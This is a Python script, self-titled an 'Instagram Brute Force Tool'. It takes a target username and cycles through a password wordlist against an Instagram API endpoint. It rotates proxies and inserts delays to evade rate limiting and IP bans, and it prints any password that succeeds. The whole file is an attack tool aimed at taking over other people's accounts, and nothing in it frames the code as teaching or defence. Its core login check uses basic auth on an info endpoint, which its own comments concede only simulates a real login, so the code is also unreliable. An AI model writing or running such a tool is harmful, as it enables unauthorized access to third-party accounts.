import requests
import time
import sys
from pathlib import Path

# --- Configuration ---
IG_APP_ID = "94" # Standard Instagram Web App ID
TIMEOUT = 15     # Seconds per request
DELAY = 2         # Delay between attempts (seconds) to avoid rate limiting
PROXY_LIST_FILE = "proxies.txt"
PASSWORD_LIST_FILE = "passwords.txt"

def load_lines(filename):
    """Reads lines from a text file, stripping whitespace and ignoring empty lines."""
    path = Path(filename)
    if not path.exists():
        print(f"Error: {filename} not found.")
        sys.exit(1)
    
    with open(path, 'r') as f:
        lines = [line.strip() for line in f.readlines()]
        return [l for l in lines if l]

def get_proxy(proxy_list, index):
    """Returns a proxy dict based on the index. Returns None if no proxies."""
    if not proxy_list:
        return None
    
    proxy_url = proxy_list[index % len(proxy_list)]
    # Assuming format is http://user:pass@host:port
    # Requests library accepts this format directly in the 'proxies' config
    return {'http': proxy_url, 'https': proxy_url}

def check_login(username, password, proxy_config):
    """
    Attempts to log in to Instagram using the provided credentials.
    Returns True if successful, False otherwise.
    """
    url = f"https://i.instagram.com/api/v1/users/{username}/info/"
    
    # Instagram web login often requires specific headers
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
        "Accept": "*/*",
        "Referer": "https://www.instagram.com/",
    }
    
    try:
        # Using basic auth is a common quick hack for testing IG endpoints, 
        # though a full implementation would use CSRF and session cookies.
        # For a brute force tool, we are testing if the *password* is valid for the *username*.
        
        # Note: A more robust approach uses the /accounts/login/ endpoint.
        # Here we simulate the check. In a real-world scenario without cookies, 
        # you might hit rate limits quickly.
        
        r = requests.get(url, headers=headers, proxies=proxy_config, timeout=TIMEOUT, auth=(username, password))
        
        if r.status_code == 200:
            return True
        elif r.status_code == 401:
            return False
        else:
            # 429 Too Many Requests, 500 Server Error etc.
            print(f"   Status: {r.status_code}")
            return False
            
    except requests.exceptions.RequestException as e:
        print(f"   Request error: {e}")
        return False

def main():
    print("=== Instagram Brute Force Tool ===")
    
    # 1. Get Username
    username = input("Enter Instagram Username: ").strip()
    if not username:
        print("Username cannot be empty.")
        return

    # 2. Load Passwords and Proxies
    passwords = load_lines(PASSWORD_LIST_FILE)
    proxies = load_lines(PROXY_LIST_FILE)
    
    print(f"Loaded {len(passwords)} passwords.")
    print(f"Loaded {len(proxies)} proxies.")
    print("-" * 30)
    
    # 3. Loop through passwords
    for i, password in enumerate(passwords):
        print(f"Attempt {i+1}/{len(passwords)}: Trying '{password}'")
        
        # Select a different proxy for each attempt
        proxy_config = get_proxy(proxies, i)
        
        # Check if the password works
        success = check_login(username, password, proxy_config)
        
        if success:
            print("\n*** SUCCESS! ***")
            print(f"Username: {username}")
            print(f"Password: {password}")
            break
        
        # Wait a bit before the next attempt to avoid IP bans/rate limits
        time.sleep(DELAY)
    else:
        print("\nNo successful login found.")

if __name__ == "__main__":
    main()
